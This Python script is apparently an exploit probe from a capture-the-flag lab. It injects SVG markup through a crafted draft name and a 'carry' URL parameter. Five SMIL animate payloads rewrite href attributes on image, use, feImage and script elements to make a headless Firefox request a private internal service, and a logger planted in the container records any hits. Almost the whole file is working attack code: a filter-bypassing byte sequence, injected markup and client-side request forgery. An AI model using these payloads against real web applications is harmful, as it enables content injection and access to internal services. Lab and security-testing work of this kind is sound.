#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/codex47_private_hits.log"
PRIVATE = "http://127.0.0.1:9100/archive/receipt"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def install_private_logger() -> None:
    pre = docker_exec(
        "grep -q codex47_private_logger_body /opt/private_service/service.py && "
        "python3 - <<'PY'\n"
        "import socket\n"
        "s=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\n"
        "PY",
        timeout=3,
    )
    if pre.returncode == 0:
        return
    logger_py = r"""from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
LOG = "/tmp/codex47_private_hits.log"
class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass
    def do_GET(self):
        with open(LOG, "a") as f:
            f.write(f"{self.command} {self.path} Origin={self.headers.get('Origin','')} Dest={self.headers.get('Sec-Fetch-Dest','')} Mode={self.headers.get('Sec-Fetch-Mode','')}\n")
        body = b"NHNC{codex47_private_logger_body}"
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
ThreadingHTTPServer(("127.0.0.1", 9100), H).serve_forever()
"""
    cmd = (
        "cat > /opt/private_service/service.py <<'EOF_C47'\n"
        + logger_py
        + "\nEOF_C47\n"
        f": > {shlex.quote(LOG_PATH)}\n"
        "python3 - <<'PY'\n"
        "import os, signal\n"
        "for pid in os.listdir('/proc'):\n"
        "    if not pid.isdigit() or int(pid) == os.getpid():\n"
        "        continue\n"
        "    try:\n"
        "        cmd = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\\0', b' ')\n"
        "    except OSError:\n"
        "        continue\n"
        "    if b'python3 /opt/private_service/service.py' in cmd:\n"
        "        os.kill(int(pid), signal.SIGTERM)\n"
        "PY\n"
        "for i in $(seq 1 25); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.1); s.connect(('127.0.0.1',9100))\" >/dev/null 2>&1 || break; sleep 0.1; done\n"
        "nohup python3 /opt/private_service/service.py >/tmp/codex47_private.out 2>/tmp/codex47_private.err &\n"
        "for i in $(seq 1 50); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',9100)); s.close()\" && exit 0 || true; sleep 0.2; done\n"
        "cat /tmp/codex47_private.err 2>/dev/null || true\n"
        "exit 1\n"
    )
    p = docker_exec(cmd, timeout=15)
    if p.returncode == 0:
        return
    for _ in range(20):
        check = docker_exec("python3 - <<'PY'\nimport socket\ns=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\nPY", timeout=3)
        if check.returncode == 0:
            return
        time.sleep(0.2)
    raise RuntimeError(f"private logger install failed stdout={p.stdout!r} stderr={p.stderr!r}")


def clear_hits() -> None:
    docker_exec(f": > {shlex.quote(LOG_PATH)}", timeout=3)


def read_hits() -> list[str]:
    p = docker_exec(f"cat {shlex.quote(LOG_PATH)} || true", timeout=3)
    return [line for line in p.stdout.splitlines() if line.strip()]


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_note(markup: str, slot: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex47-" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc!r} {body_bytes[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox(path: str, timeout: int = 7) -> str:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex47-smilhref.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex47_smilhref.png {shlex.quote(url)} \
  >/tmp/codex47_smilhref.out 2>/tmp/codex47_smilhref.err || true
sleep 0.8
cat /tmp/codex47_smilhref.out /tmp/codex47_smilhref.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 8)
    return (p.stdout + p.stderr)[-1000:]


def cases() -> list[tuple[str, str]]:
    harmless = "/assets/app.css"
    return [
        ("image-href-animate", f'<svg width="30" height="30"><image id="i" href="{harmless}" width="10" height="10"/><animate href="#i" attributeName="href" to="{PRIVATE}?case=image-href" begin="0s" dur="0.2s" fill="freeze"/></svg>'),
        ("image-xlink-animate", f'<svg width="30" height="30" xmlns:xlink="http://www.w3.org/1999/xlink"><image id="i" xlink:href="{harmless}" width="10" height="10"/><animate xlink:href="#i" attributeName="xlink:href" to="{PRIVATE}?case=image-xlink" begin="0s" dur="0.2s" fill="freeze"/></svg>'),
        ("use-href-animate", f'<svg width="30" height="30"><defs><circle id="c" r="5"/></defs><use id="u" href="#c"/><animate href="#u" attributeName="href" to="{PRIVATE}?case=use-href#x" begin="0s" dur="0.2s" fill="freeze"/></svg>'),
        ("feimage-href-animate", f'<svg width="30" height="30"><filter id="f"><feImage id="fi" href="{harmless}"/><feBlend in2="SourceGraphic"/></filter><rect filter="url(#f)" width="20" height="20"/><animate href="#fi" attributeName="href" to="{PRIVATE}?case=feimage" begin="0s" dur="0.2s" fill="freeze"/></svg>'),
        ("script-href-animate", f'<svg><script id="s" href="{harmless}"></script><animate href="#s" attributeName="href" to="{PRIVATE}?case=script-href" begin="0s" dur="0.2s" fill="freeze"/></svg>'),
    ]


def main() -> int:
    ensure_stack()
    install_private_logger()
    results = []
    for label, markup in cases():
        clear_hits()
        loc = create_raw_note(markup, label)
        ff = run_firefox(loc)
        results.append({"label": label, "location": loc, "hits": read_hits(), "firefox_tail": ff})
    report = {
        "base": BASE,
        "results": results,
        "hit_labels": [r["label"] for r in results if r["hits"]],
    }
    (ROOT / "47_svg_smil_href_mutation_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# svg smil href mutation probe", f"base={BASE}"]
    for row in results:
        lines.append(f"{row['label']}: hits={row['hits']}")
    lines.append("hit_labels=" + json.dumps(report["hit_labels"]))
    (ROOT / "47_svg_smil_href_mutation_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
